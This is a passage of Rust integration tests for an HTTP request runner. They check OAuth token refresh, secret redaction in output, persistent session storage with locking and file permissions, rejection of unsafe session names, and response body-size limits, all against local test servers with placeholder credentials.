    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 6);
    for index in [0usize, 2, 4] {
        assert_eq!(requests[index].target, "/token");
        let form = form_pairs(&requests[index].body);
        assert_eq!(
            form.get("grant_type").map(String::as_str),
            Some("refresh_token")
        );
        assert_eq!(
            form.get("refresh_token").map(String::as_str),
            Some(original_refresh)
        );
    }
    for (index, expected) in [
        (1usize, "Bearer keep-access-1"),
        (3usize, "Bearer keep-access-2"),
        (5usize, "Bearer keep-access-3"),
    ] {
        assert_eq!(
            requests[index]
                .headers
                .get("authorization")
                .map(String::as_str),
            Some(expected)
        );
    }
    assert_no_leaks(
        &out,
        &[
            secret,
            original_refresh,
            "keep-access-1",
            "keep-access-2",
            "keep-access-3",
            "keep-token-only-1",
            "keep-token-only-2",
            "keep-token-only-3",
        ],
        "refresh keep old",
    );
}

#[test]
fn oauth_prerefresh_failure_marks_failed_and_redacts_body() {
    let dir = TestDir::new("oauth-prerefresh-fail");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"presend-access","expires_in":1,"token_only":"presend-token-only"}"#,
        ),
        script_response(200, r#"{"step":1}"#),
        script_response(400, r#"{"error":"presend-refresh-marker"}"#),
    ]);
    let base = server.base();
    let secret = "presend-client-secret-3e7b";
    let original_refresh = "presend-original-refresh-4c8a";
    dir.write(
        "presend.http",
        &format!(
            "\
@scope = read write
# @oauth refresh_token {base}/token client_id=presend-client client_secret={{{{secret:oauth_presend_secret}}}} refresh_token={{{{secret:oauth_presend_refresh}}}} scope={{{{scope}}}}
# @assert status == 200
GET {base}/protected?n=1
###
# @oauth refresh_token {base}/token client_id=presend-client client_secret={{{{secret:oauth_presend_secret}}}} refresh_token={{{{secret:oauth_presend_refresh}}}} scope={{{{scope}}}}
# @assert status == 200
GET {base}/protected?n=2
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "presend.http", "--json"],
        &[
            ("SUZI_SECRET_OAUTH_PRESEND_SECRET", secret),
            ("SUZI_SECRET_OAUTH_PRESEND_REFRESH", original_refresh),
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 3);
    assert_eq!(requests[0].target, "/token");
    assert_eq!(requests[1].target, "/protected?n=1");
    assert_eq!(requests[2].target, "/token");
    let form = form_pairs(&requests[2].body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("refresh_token")
    );
    assert_eq!(
        form.get("refresh_token").map(String::as_str),
        Some(original_refresh)
    );
    assert_eq!(form.get("scope").map(String::as_str), Some("read write"));

    let doc = json(&out);
    assert_eq!(doc["summary"]["total"], 2);
    assert_eq!(doc["summary"]["passed"], 1);
    assert_eq!(doc["summary"]["failed"], 1);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(doc["results"][1]["status"], Value::Null);
    let error = doc["results"][1]["error"].as_str().unwrap();
    assert!(error.contains("HTTP 400"), "{error}");
    assert!(doc["results"][1].get("response").is_none(), "{doc}");
    assert_no_leaks(
        &out,
        &[
            secret,
            original_refresh,
            "presend-access",
            "presend-token-only",
            "presend-refresh-marker",
        ],
        "prerefresh failure",
    );
}

#[test]
fn oauth_401_refresh_failure_marks_failed_and_redacts_body() {
    let dir = TestDir::new("oauth-401-refresh-fail");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"fail401-access","expires_in":3600,"token_only":"fail401-token-only"}"#,
        ),
        script_response(401, r#"{"intermediate":"fail401-intermediate"}"#),
        script_response(400, r#"{"error":"fail401-refresh-marker"}"#),
    ]);
    let base = server.base();
    let secret = "fail401-client-secret-2b6d";
    dir.write(
        "fail401.http",
        &format!(
            "\
# @oauth client_credentials {base}/token client_id=fail401-client client_secret={{{{secret:oauth_fail401_secret}}}}
# @assert status == 200
GET {base}/protected
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "fail401.http", "--json"],
        &[("SUZI_SECRET_OAUTH_FAIL401_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 3);
    assert_eq!(requests[0].target, "/token");
    assert_eq!(requests[1].target, "/protected");
    assert_eq!(requests[2].target, "/token");
    let form = form_pairs(&requests[2].body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("client_credentials")
    );

    let doc = json(&out);
    assert_eq!(doc["summary"]["total"], 1);
    assert_eq!(doc["summary"]["passed"], 0);
    assert_eq!(doc["summary"]["failed"], 1);
    let error = doc["results"][0]["error"].as_str().unwrap();
    assert!(error.contains("HTTP 400"), "{error}");
    assert!(doc["results"][0].get("response").is_none(), "{doc}");
    assert!(
        doc["results"][0]["assertions"]
            .as_array()
            .unwrap()
            .is_empty()
    );
    assert_no_leaks(
        &out,
        &[
            secret,
            "fail401-access",
            "fail401-token-only",
            "fail401-refresh-marker",
            "fail401-intermediate",
        ],
        "401 refresh failure",
    );
}

#[test]
fn session_persists_cookies_across_runs_with_permissions_and_gitignore() {
    let dir = TestDir::new("session-cookies");
    let server = TestServer::start();
    let base = server.base();
    let cookie = "cookie-secret-5a7c";
    dir.write(
        "login.http",
        &format!(
            "\
# @name login
POST {base}/session-login
Content-Type: application/json

{{}}
"
        ),
    );
    dir.write(
        "me.http",
        &format!(
            "\
# @name me
# @assert status == 200
# @assert jsonpath $.authorized == true
GET {base}/session-me
"
        ),
    );

    let out = suzi(
        dir.path(),
        &["run", "login.http", "--session", "dev", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &[cookie], "session login");

    let out = suzi(
        dir.path(),
        &["run", "me.http", "--session", "dev", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &[cookie], "session me");
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    let seen = doc["results"][0]["response"]["headers"]["x-session-seen"]
        .as_str()
        .unwrap();
    assert!(seen.contains("sid=***"), "{seen}");
    assert_eq!(
        server
            .requests()
            .last()
            .unwrap()
            .headers
            .get("cookie")
            .map(String::as_str),
        Some("sid=cookie-secret-5a7c")
    );

    let session_dir = dir.path().join(".suzi/sessions/dev");
    let state_file = session_dir.join("state.json");
    assert!(state_file.is_file());
    #[cfg(unix)]
    {
        assert_eq!(
            fs::metadata(&session_dir).unwrap().permissions().mode() & 0o777,
            0o700
        );
        assert_eq!(
            fs::metadata(&state_file).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }
    let state = fs::read_to_string(&state_file).unwrap();
    assert!(
        state.contains(cookie),
        "session state should persist the cookie"
    );
    let gitignore = fs::read_to_string(dir.path().join(".suzi/.gitignore")).unwrap();
    assert!(
        gitignore
            .lines()
            .any(|line| line.trim() == "secrets.local.toml"),
        "{gitignore}"
    );
    assert!(
        gitignore.lines().any(|line| line.trim() == "sessions/"),
        "{gitignore}"
    );
}

#[test]
fn session_reuses_oauth_token_across_runs_and_redacts_loaded_values() {
    let dir = TestDir::new("session-oauth-reuse");
    let server = TestServer::start();
    let base = server.base();
    let secret = "session-oauth-secret-4e2f";
    let token = "oauth-bearer-token-7c3d";
    dir.write(
        "oauth.http",
        &format!(
            "\
# @oauth client_credentials {base}/oauth/token client_id=session-client client_secret={{{{secret:session_oauth_secret}}}} scope=read
# @assert status == 200
GET {base}/oauth/protected
"
        ),
    );
    let envs = [("SUZI_SECRET_SESSION_OAUTH_SECRET", secret)];
    for run in 0..2 {
        let out = suzi_with_env(
            dir.path(),
            &["run", "oauth.http", "--session", "oauth", "--json"],
            &envs,
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "run {run} stderr: {}",
            stderr(&out)
        );
        assert_no_leaks(&out, &[secret, token], &format!("session oauth run {run}"));
        let doc = json(&out);
        assert_eq!(
            doc["summary"],
            serde_json::json!({"total": 1, "passed": 1, "failed": 0})
        );
        let body = doc["results"][0]["response"]["body"].as_str().unwrap();
        assert!(body.contains("Bearer ***"), "{body}");
    }
    let requests = server.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target == "/oauth/token")
            .count(),
        1
    );
    let protected: Vec<_> = requests
        .iter()
        .filter(|r| r.target.starts_with("/oauth/protected"))
        .collect();
    assert_eq!(protected.len(), 2);
    for request in protected {
        assert_eq!(
            request.headers.get("authorization").map(String::as_str),
            Some("Bearer oauth-bearer-token-7c3d")
        );
    }
}

#[test]
fn session_oauth_refreshes_from_persisted_state_and_rotates_refresh_token() {
    let dir = TestDir::new("session-oauth-refresh");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"session-access-one-a1","refresh_token":"session-refresh-one-b1","expires_in":1}"#,
        ),
        script_response(200, r#"{"seen":"ok"}"#),
        script_response(
            200,
            r#"{"access_token":"session-access-two-c2","refresh_token":"session-refresh-two-d2","expires_in":3600}"#,
        ),
        script_response(200, r#"{"ok":true}"#),
    ]);
    let base = server.base();
    let initial_refresh = "session-initial-refresh-e0";
    let secret = "session-refresh-secret-f3";
    dir.write(
        "refresh.http",
        &format!(
            "\
@refresh = {initial_refresh}
# @oauth refresh_token {base}/token refresh_token={{{{refresh}}}} client_id=session-client client_secret={{{{secret:session_refresh_secret}}}} scope=read
# @assert status == 200
GET {base}/protected
"
        ),
    );
    let envs = [("SUZI_SECRET_SESSION_REFRESH_SECRET", secret)];
    let leaks = [
        initial_refresh,
        secret,
        "session-access-one-a1",
        "session-refresh-one-b1",
        "session-access-two-c2",
        "session-refresh-two-d2",
    ];
    for run in 0..2 {
        let out = suzi_with_env(
            dir.path(),
            &["run", "refresh.http", "--session", "oauth", "--json"],
            &envs,
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "run {run} stderr: {}",
            stderr(&out)
        );
        assert_no_leaks(&out, &leaks, &format!("session oauth refresh run {run}"));
    }

    let requests = server.requests();
    assert_eq!(requests.len(), 4);
    let initial_form = form_pairs(&requests[0].body);
    assert_eq!(
        initial_form.get("grant_type").map(String::as_str),
        Some("refresh_token")
    );
    assert_eq!(
        initial_form.get("refresh_token").map(String::as_str),
        Some(initial_refresh)
    );
    assert_eq!(
        requests[1].headers.get("authorization").map(String::as_str),
        Some("Bearer session-access-one-a1")
    );
    assert_eq!(requests[2].target, "/token");
    let refresh_form = form_pairs(&requests[2].body);
    assert_eq!(
        refresh_form.get("grant_type").map(String::as_str),
        Some("refresh_token")
    );
    assert_eq!(
        refresh_form.get("refresh_token").map(String::as_str),
        Some("session-refresh-one-b1")
    );
    assert_eq!(
        refresh_form.get("client_id").map(String::as_str),
        Some("session-client")
    );
    assert_eq!(
        refresh_form.get("client_secret").map(String::as_str),
        Some(secret)
    );
    assert_eq!(refresh_form.get("scope").map(String::as_str), Some("read"));
    assert_eq!(
        requests[3].headers.get("authorization").map(String::as_str),
        Some("Bearer session-access-two-c2")
    );

    let state = fs::read_to_string(dir.path().join(".suzi/sessions/oauth/state.json")).unwrap();
    assert!(state.contains("session-access-two-c2"), "{state}");
    assert!(state.contains("session-refresh-two-d2"), "{state}");
    assert!(!state.contains("session-refresh-one-b1"), "{state}");
}

#[test]
fn session_corrupt_invalid_and_symlinked_names_are_config_errors_before_requests() {
    let dir = TestDir::new("session-errors");
    let server = TestServer::start();
    dir.write(
        "ok.http",
        &format!("# @name ok\nGET {}/me\n", server.base()),
    );
    dir.write(".suzi/sessions/corrupt/state.json", "{ not valid json");
    dir.write("outside/state.json", r#"{"oauth":{},"cookies":[]}"#);
    fs::create_dir_all(dir.path().join(".suzi/sessions")).unwrap();
    #[cfg(unix)]
    symlink(
        dir.path().join("outside"),
        dir.path().join(".suzi/sessions/link"),
    )
    .unwrap();

    #[cfg_attr(not(unix), allow(unused_mut))]
    let mut cases = vec![
        (vec!["run", "ok.http", "--session", "corrupt"], "corrupt"),
        (
            vec!["run", "ok.http", "--session", "bad/name"],
            "invalid session name",
        ),
    ];
    #[cfg(unix)]
    cases.push((vec!["run", "ok.http", "--session", "link"], "symlink"));
    for (args, needle) in cases {
        let out = suzi(dir.path(), &args);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{args:?} stdout: {} stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "{args:?} stdout: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains("error:"), "{args:?} stderr: {err}");
        assert!(err.contains(needle), "{args:?} stderr: {err}");
    }
    assert_eq!(server.request_count(), 0);

    dir.write("suzi.toml", "[defaults]\nsession = \"bad name\"\n");
    let out = suzi(dir.path(), &["run", "ok.http"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("invalid session name"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn session_config_default_and_cli_override_select_session() {
    let dir = TestDir::new("session-config");
    let server = TestServer::start();
    let base = server.base();
    dir.write("suzi.toml", "[defaults]\nsession = \"cfg\"\n");
    dir.write(
        "login.http",
        &format!("POST {base}/session-login\nContent-Type: application/json\n\n{{}}\n"),
    );
    dir.write(
        "me.http",
        &format!("# @name me\n# @assert status == 200\nGET {base}/session-me\n"),
    );

    let out = suzi(dir.path(), &["run", "login.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(dir.path().join(".suzi/sessions/cfg/state.json").is_file());

    let out = suzi(
        dir.path(),
        &["run", "me.http", "--session", "cli", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["results"][0]["status"], 401);
    assert!(dir.path().join(".suzi/sessions/cli/state.json").is_file());

    let out = suzi(dir.path(), &["run", "me.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));

    let out = suzi(
        dir.path(),
        &["run", "me.http", "--session", "cfg", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
}

#[test]
fn session_list_and_rm_are_names_only_sorted_and_idempotent() {
    let dir = TestDir::new("session-list-rm");
    let marker = "session-content-marker-77aa";
    dir.write(
        ".suzi/sessions/beta/state.json",
        &format!(r#"{{"oauth":{{}},"cookies":[],"marker":"{marker}"}}"#),
    );
    dir.write(
        ".suzi/sessions/alpha/state.json",
        r#"{"oauth":{},"cookies":[]}"#,
    );

    let out = suzi(dir.path(), &["session", "list"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "alpha\nbeta\n");
    assert!(!stdout(&out).contains(marker));

    let out = suzi(dir.path(), &["session", "rm", "alpha"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out).trim(), "alpha");
    assert!(!stdout(&out).contains(marker));
    assert!(!dir.path().join(".suzi/sessions/alpha").exists());

    let out = suzi(dir.path(), &["session", "rm", "missing"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out).trim(), "missing");

    let out = suzi(dir.path(), &["session", "rm", "../escape"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());
    assert!(
        stderr(&out).contains("invalid session name"),
        "{}",
        stderr(&out)
    );

    let out = suzi(dir.path(), &["session", "rm", "beta"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out).trim(), "beta");
    assert!(!stdout(&out).contains(marker));
    let out = suzi(dir.path(), &["session", "list"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());

    let empty = TestDir::new("session-list-empty");
    let out = suzi(empty.path(), &["session", "list"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());
}

#[test]
fn concurrent_runs_on_shared_session_preserve_cookies_and_oauth_tokens() {
    let dir = TestDir::new("session-concurrent-shared");
    let (held_tx, held_rx) = mpsc::channel::<()>();
    let (release_tx, release_rx) = mpsc::channel::<()>();
    let held_tx = Mutex::new(held_tx);
    let release_rx = Arc::new(Mutex::new(release_rx));
    let server = ThreadedServer::start(move |req| {
        let path = req.target.split('?').next().unwrap_or("/");
        match path {
            "/oauth/a" => {
                let _ = held_tx.lock().unwrap().send(());
                let _ = release_rx.lock().unwrap().recv();
                Response {
                    status: 200,
                    headers: vec![
                        ("Content-Type".into(), "application/json".into()),
                        ("Set-Cookie".into(), "alpha=cookie-alpha; Path=/".into()),
                    ],
                    body: br#"{"access_token":"session-token-a","token_type":"Bearer"}"#.to_vec(),
                }
            }
            "/oauth/b" => Response {
                status: 200,
                headers: vec![
                    ("Content-Type".into(), "application/json".into()),
                    ("Set-Cookie".into(), "beta=cookie-beta; Path=/".into()),
                ],
                body: br#"{"access_token":"session-token-b","token_type":"Bearer"}"#.to_vec(),
            },
            _ => json_response(200, r#"{"ok":true}"#),
        }
    });
    let base = server.base();
    let envs = [("SUZI_SECRET_SESSION_LOCK_SECRET", "session-lock-secret-1")];
    dir.write(
        "a.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/a client_id=client-a client_secret={{{{secret:session_lock_secret}}}} scope=a\nGET {base}/protected-a\n"
        ),
    );
    dir.write(
        "b.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/b client_id=client-b client_secret={{{{secret:session_lock_secret}}}} scope=b\nGET {base}/protected-b\n"
        ),
    );

    let run_a = spawn_suzi_with_env(
        dir.path(),
        &["run", "a.http", "--session", "shared", "--json"],
        &envs,
    );
    held_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("run A should reach its token endpoint");
    let run_b = spawn_suzi_with_env(
        dir.path(),
        &["run", "b.http", "--session", "shared", "--json"],
        &envs,
    );
    let (done_tx, done_rx) = mpsc::channel();
    let run_b_thread = thread::spawn(move || {
        let out = run_b.wait_with_output().unwrap();
        let _ = done_tx.send(());
        out
    });
    let b_finished_before_release = done_rx.recv_timeout(Duration::from_millis(800)).is_ok();
    release_tx.send(()).unwrap();
    let out_a = run_a.wait_with_output().unwrap();
    let out_b = run_b_thread.join().unwrap();
    assert_eq!(
        out_a.status.code(),
        Some(0),
        "run A stderr: {}",
        stderr(&out_a)
    );
    assert_eq!(
        out_b.status.code(),
        Some(0),
        "run B stderr: {}",
        stderr(&out_b)
    );
    assert!(
        !b_finished_before_release,
        "run B should wait for the shared session lock"
    );

    let state = fs::read_to_string(dir.path().join(".suzi/sessions/shared/state.json"))
        .expect("shared session state should exist");
    for needle in [
        "session-token-a",
        "session-token-b",
        "cookie-alpha",
        "cookie-beta",
    ] {
        assert!(
            state.contains(needle),
            "shared session state lost {needle}: {state}"
        );
    }
    let targets: Vec<String> = server
        .requests()
        .into_iter()
        .map(|req| req.target)
        .collect();
    assert!(
        targets.iter().any(|target| target == "/oauth/a"),
        "{targets:?}"
    );
    assert!(
        targets.iter().any(|target| target == "/oauth/b"),
        "{targets:?}"
    );
    let out = suzi(dir.path(), &["session", "list"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "shared\n");
}

#[test]
fn concurrent_runs_on_distinct_sessions_do_not_block_each_other() {
    let dir = TestDir::new("session-concurrent-distinct");
    let (held_tx, held_rx) = mpsc::channel::<()>();
    let (release_tx, release_rx) = mpsc::channel::<()>();
    let held_tx = Mutex::new(held_tx);
    let release_rx = Arc::new(Mutex::new(release_rx));
    let server = ThreadedServer::start(move |req| {
        let path = req.target.split('?').next().unwrap_or("/");
        if path == "/slow" {
            let _ = held_tx.lock().unwrap().send(());
            let _ = release_rx.lock().unwrap().recv();
        }
        json_response(200, r#"{"ok":true}"#)
    });
    let base = server.base();
    dir.write("slow.http", &format!("GET {base}/slow\n"));
    dir.write("fast.http", &format!("GET {base}/fast\n"));

    let run_slow = spawn_suzi_with_env(
        dir.path(),
        &["run", "slow.http", "--session", "slow", "--json"],
        &[],
    );
    held_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("slow run should reach the server");
    let run_fast = spawn_suzi_with_env(
        dir.path(),
        &["run", "fast.http", "--session", "fast", "--json"],
        &[],
    );
    let (done_tx, done_rx) = mpsc::channel();
    let fast_thread = thread::spawn(move || {
        let out = run_fast.wait_with_output().unwrap();
        let _ = done_tx.send(());
        out
    });
    let fast_done = done_rx.recv_timeout(Duration::from_secs(3));
    release_tx.send(()).unwrap();
    let out_slow = run_slow.wait_with_output().unwrap();
    let out_fast = fast_thread.join().unwrap();
    assert_eq!(
        out_slow.status.code(),
        Some(0),
        "slow stderr: {}",
        stderr(&out_slow)
    );
    assert_eq!(
        out_fast.status.code(),
        Some(0),
        "fast stderr: {}",
        stderr(&out_fast)
    );
    assert!(
        fast_done.is_ok(),
        "fast run on a distinct session was blocked by the slow session"
    );
    assert!(dir.path().join(".suzi/sessions/slow/state.json").is_file());
    assert!(dir.path().join(".suzi/sessions/fast/state.json").is_file());
}

#[test]
fn session_dry_run_and_replay_do_not_read_or_write_session_state() {
    let dir = TestDir::new("session-dry-replay");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "ping.http",
        &format!("# @name ping\n# @assert status == 200\nGET {base}/me\n"),
    );
    let corrupt_path = dir.write(".suzi/sessions/ghost/state.json", "not-json");

    let out = suzi(
        dir.path(),
        &["run", "ping.http", "--dry-run", "--session", "ghost"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 0);
    assert_eq!(fs::read_to_string(&corrupt_path).unwrap(), "not-json");

    let out = suzi(
        dir.path(),
        &["run", "ping.http", "--dry-run", "--session", "fresh"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!dir.path().join(".suzi/sessions/fresh").exists());

    let out = suzi(
        dir.path(),
        &["run", "ping.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let before = server.request_count();

    let out = suzi(
        dir.path(),
        &[
            "run",
            "ping.http",
            "--replay",
            "fixtures",
            "--session",
            "ghost",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["results"][0]["status"], 200);
    assert_eq!(server.request_count(), before);
    assert_eq!(fs::read_to_string(&corrupt_path).unwrap(), "not-json");

    let out = suzi(
        dir.path(),
        &[
            "run",
            "ping.http",
            "--replay",
            "fixtures",
            "--session",
            "fresh2",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!dir.path().join(".suzi/sessions/fresh2").exists());
}

#[test]
fn body_limit_json_default_boundaries_utf8_zero_and_full() {
    let dir = TestDir::new("body-limit-json");
    let server = TestServer::start();
    let base = server.base();
    dir.write("status.http", &format!("GET {base}/status/200\n"));
    dir.write("empty.http", &format!("GET {base}/empty\n"));
    dir.write("utf8.http", &format!("GET {base}/utf8\n"));
    dir.write("big.http", &format!("GET {base}/big\n"));

    let out = suzi(dir.path(), &["run", "status.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(
        json(&out)["results"][0]["response"],
        serde_json::json!({
            "status": 200,
            "headers": {"connection": "close", "content-length": "12", "content-type": "application/json"},
            "body": "{\"code\":200}",
            "truncated": false
        })
    );

    let out = suzi(
        dir.path(),
        &["run", "status.http", "--json", "--body-limit", "12"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "{\"code\":200}");
    assert_eq!(value["results"][0]["response"]["truncated"], false);

    let out = suzi(
        dir.path(),
        &["run", "status.http", "--json", "--body-limit", "11"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "{\"code\":200");
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "status.http", "--json", "--body-limit", "0"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "");
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "empty.http", "--json", "--body-limit", "0"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "");
    assert_eq!(value["results"][0]["response"]["truncated"], false);

    let out = suzi(
        dir.path(),
        &["run", "utf8.http", "--json", "--body-limit", "4"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "aé");
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "utf8.http", "--json", "--body-limit", "3"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["response"]["body"], "aé");
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "big.http", "--json", "--body-limit", "full"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    let body = value["results"][0]["response"]["body"].as_str().unwrap();
    assert_eq!(body.len(), 5000);
    assert_eq!(value["results"][0]["response"]["truncated"], false);
}

#[test]
fn body_limit_config_cli_override_and_invalid_values_before_send() {
    let dir = TestDir::new("body-limit-config");
    let server = TestServer::start();
    dir.write("big.http", &format!("GET {}/big\n", server.base()));
    dir.write("suzi.toml", "[defaults]\nbody_limit = 5\n");

    let out = suzi(dir.path(), &["run", "big.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .len(),
        5
    );
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "big.http", "--json", "--body-limit", "8"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .len(),
        8
    );
    assert_eq!(value["results"][0]["response"]["truncated"], true);

    let out = suzi(
        dir.path(),
        &["run", "big.http", "--json", "--body-limit", "full"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .len(),
        5000
    );
    assert_eq!(value["results"][0]["response"]["truncated"], false);

    dir.write("suzi.toml", "[defaults]\nbody_limit = \"full\"\n");
    let out = suzi(dir.path(), &["run", "big.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .len(),
        5000
    );
    assert_eq!(value["results"][0]["response"]["truncated"], false);

    let before = server.request_count();
    for args in [
        vec!["run", "big.http", "--json", "--body-limit", "nope"],
        vec!["run", "big.http", "--json", "--body-limit=-1"],
        vec!["run", "big.http", "--json", "--body-limit", "1.5"],
    ] {
        let out = suzi(dir.path(), &args);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{args:?} stderr: {}",
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "{args:?} stdout: {}", stdout(&out));
        assert!(
            stderr(&out).contains("invalid"),
            "{args:?} stderr: {}",
            stderr(&out)
        );
        assert_eq!(server.request_count(), before, "{args:?} sent a request");
    }

    for content in [
        "[defaults]\nbody_limit = -1\n",
        "[defaults]\nbody_limit = \"123\"\n",
        "[defaults]\nbody_limit = [1]\n",
    ] {
        dir.write("suzi.toml", content);
        let out = suzi(dir.path(), &["run", "big.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{content:?} stderr: {}",
            stderr(&out)
        );
        assert!(
            stdout(&out).is_empty(),
            "{content:?} stdout: {}",
            stdout(&out)
        );
        let err = stderr(&out);
        assert!(
            err.contains("suzi.toml") && err.contains("body_limit"),
            "{err}"
        );
        assert_eq!(server.request_count(), before, "{content:?} sent a request");
    }
}

#[test]
fn verbose_human_redacts_response_headers_and_body_and_honors_limit() {
    let dir = TestDir::new("verbose-redaction");
    let server = TestServer::start();
    let base = server.base();
    let secret = "redact-tok-7e21";
    dir.write(
        "echo.http",
        &format!(
            "# @name echo\nGET {base}/redact-echo?token={{{{secret:api_token}}}}\nX-Custom: {{{{secret:api_token}}}}\n"
        ),
    );
    let env = [("SUZI_SECRET_API_TOKEN", secret)];

    let out = suzi_with_env(dir.path(), &["run", "echo.http", "--verbose"], &env);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.starts_with("PASS  echo  200  "), "{human}");
    assert!(human.contains("  status: 200\n"), "{human}");
    assert!(
        human.contains("  content-type: application/json\n"),
        "{human}"
    );
    assert!(
        human.contains("  x-echo-target: /redact-echo?token=***\n"),
        "{human}"
    );
    assert!(human.contains("  x-echo-custom: ***\n"), "{human}");
    assert!(human.contains("\"custom\":\"***\""), "{human}");
    assert!(
        human.contains("\"target\":\"/redact-echo?token=***\""),
        "{human}"
    );
    assert!(
